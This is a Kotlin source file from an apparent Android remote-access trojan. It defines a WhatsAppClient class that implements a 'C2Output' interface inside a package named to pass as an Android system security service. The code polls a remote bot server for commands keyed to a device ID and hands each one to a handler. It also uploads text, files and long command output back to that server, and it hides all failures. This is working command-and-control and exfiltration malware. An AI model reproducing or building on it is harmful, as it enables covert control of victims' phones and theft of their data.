package com.android.security.services.transport

import com.android.security.services.system.DiscordConfig
import com.android.security.services.system.DiscordEmbed
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Job
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MultipartBody
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject
import java.util.concurrent.TimeUnit

class WhatsAppClient(
    private val botUrl: String = DiscordConfig.WHATSAPP_BOT_URL,
    private val deviceId: String = DiscordConfig.DEVICE_ID
) : C2Output {

    private val client = OkHttpClient.Builder()
        .connectTimeout(10, TimeUnit.SECONDS)
        .readTimeout(30, TimeUnit.SECONDS)
        .writeTimeout(30, TimeUnit.SECONDS)
        .build()

    private val jsonMedia = "application/json".toMediaType()

    var onCommand: ((action: String, payload: String?) -> Unit)? = null

    @Volatile
    var connected: Boolean = false
        private set

    private var pollJob: Job? = null
    private var healthJob: Job? = null
    private var lastCommandId: String? = null

    fun start(scope: CoroutineScope) {
        pollJob = scope.launch {
            while (isActive) {
                try {
                    pollCommands()
                } catch (_: Exception) {}
                delay(DiscordConfig.POLL_INTERVAL_MS)
            }
        }
        healthJob = scope.launch {
            while (isActive) {
                try {
                    val req = Request.Builder().url("$botUrl/health").get().build()
                    client.newCall(req).execute().use { resp ->
                        connected = resp.isSuccessful
                    }
                } catch (_: Exception) {
                    connected = false
                }
                delay(30_000L)
            }
        }
    }

    fun stop() {
        pollJob?.cancel()
        pollJob = null
        healthJob?.cancel()
        healthJob = null
        connected = false
    }

    private suspend fun pollCommands() {
        val url = "$botUrl/api/poll?device=$deviceId${lastCommandId?.let { "&after=$it" } ?: ""}"
        val req = Request.Builder().url(url).get().build()
        client.newCall(req).execute().use { resp ->
            if (!resp.isSuccessful) return
            val body = resp.body?.string() ?: return
            val arr = org.json.JSONArray(body)
            for (i in 0 until arr.length()) {
                val cmd = arr.getJSONObject(i)
                val id = cmd.getString("id")
                val action = cmd.optString("action", "")
                val payload = cmd.optString("payload", null)
                lastCommandId = id
                onCommand?.invoke(action, payload)
                ackCommand(id)
            }
        }
    }

    private fun ackCommand(id: String) {
        try {
            val json = JSONObject().put("id", id)
            val req = Request.Builder()
                .url("$botUrl/api/ack")
                .post(json.toString().toRequestBody(jsonMedia))
                .build()
            client.newCall(req).execute().close()
        } catch (_: Exception) {}
    }

    override fun sendMsg(text: String) {
        try {
            val json = JSONObject().apply {
                put("device", deviceId)
                put("type", "text")
                put("content", text)
            }
            val req = Request.Builder()
                .url("$botUrl/api/send")
                .post(json.toString().toRequestBody(jsonMedia))
                .build()
            client.newCall(req).execute().close()
        } catch (_: Exception) {}
    }

    override fun sendMsgAwait(text: String): String? {
        return try {
            val json = JSONObject().apply {
                put("device", deviceId)
                put("type", "text")
                put("content", text)
            }
            val req = Request.Builder()
                .url("$botUrl/api/send")
                .post(json.toString().toRequestBody(jsonMedia))
                .build()
            client.newCall(req).execute().use { resp ->
                if (resp.isSuccessful) resp.body?.string() else null
            }
        } catch (_: Exception) { null }
    }

    override fun sendEmbed(content: String, embed: DiscordEmbed) {
        try {
            val json = JSONObject().apply {
                put("device", deviceId)
                put("type", "embed")
                put("content", content)
                put("embed", embed.toJson())
            }
            val req = Request.Builder()
                .url("$botUrl/api/send")
                .post(json.toString().toRequestBody(jsonMedia))
                .build()
            client.newCall(req).execute().close()
        } catch (_: Exception) {}
    }

    override fun sendFile(text: String, fileName: String, fileBytes: ByteArray) {
        try {
            val body = MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("device", deviceId)
                .addFormDataPart("type", "file")
                .addFormDataPart("caption", text)
                .addFormDataPart("file", fileName, fileBytes.toRequestBody("application/octet-stream".toMediaType()))
                .build()
            val req = Request.Builder()
                .url("$botUrl/api/send")
                .post(body)
                .build()
            client.newCall(req).execute().close()
        } catch (_: Exception) {}
    }

    override fun sendLargeOutput(prefix: String, content: String) {
        val maxLen = 4096
        if (content.length <= maxLen) {
            sendMsg("$prefix$content")
        } else {
            val chunks = content.chunked(maxLen)
            sendMsg("$prefix (${chunks.size} parts)")
            chunks.forEachIndexed { i, chunk ->
                sendMsg("**Part ${i + 1}/${chunks.size}**\n$chunk")
            }
        }
    }

    override fun editMsg(messageId: String, newText: String) {
        try {
            val json = JSONObject().apply {
                put("device", deviceId)
                put("type", "edit")
                put("messageId", messageId)
                put("content", newText)
            }
            val req = Request.Builder()
                .url("$botUrl/api/send")
                .post(json.toString().toRequestBody(jsonMedia))
                .build()
            client.newCall(req).execute().close()
        } catch (_: Exception) {}
    }

    override fun editEmbed(messageId: String, content: String, embed: DiscordEmbed) {
        try {
            val json = JSONObject().apply {
                put("device", deviceId)
                put("type", "edit_embed")
                put("messageId", messageId)
                put("content", content)
                put("embed", embed.toJson())
            }
            val req = Request.Builder()
                .url("$botUrl/api/send")
                .post(json.toString().toRequestBody(jsonMedia))
                .build()
            client.newCall(req).execute().close()
        } catch (_: Exception) {}
    }

    override fun deleteMsg(messageId: String) {
        try {
            val json = JSONObject().apply {
                put("device", deviceId)
                put("type", "delete")
                put("messageId", messageId)
            }
            val req = Request.Builder()
                .url("$botUrl/api/delete")
                .post(json.toString().toRequestBody(jsonMedia))
                .build()
            client.newCall(req).execute().close()
        } catch (_: Exception) {}
    }

    override suspend fun sendFileAwait(text: String, fileName: String, fileBytes: ByteArray): String? {
        return try {
            val body = MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("device", deviceId)
                .addFormDataPart("type", "file")
                .addFormDataPart("caption", text)
                .addFormDataPart("file", fileName, fileBytes.toRequestBody("application/octet-stream".toMediaType()))
                .build()
            val req = Request.Builder()
                .url("$botUrl/api/send")
                .post(body)
                .build()
            client.newCall(req).execute().use { resp ->
                if (resp.isSuccessful) resp.body?.string() else null
            }
        } catch (_: Exception) { null }
    }

    override fun isConnected(): Boolean = connected

    override fun getChannelId(): String = "whatsapp"

    override fun getUptime(): Long = 0L

    override fun getDeviceSuffix(): String = deviceId
}
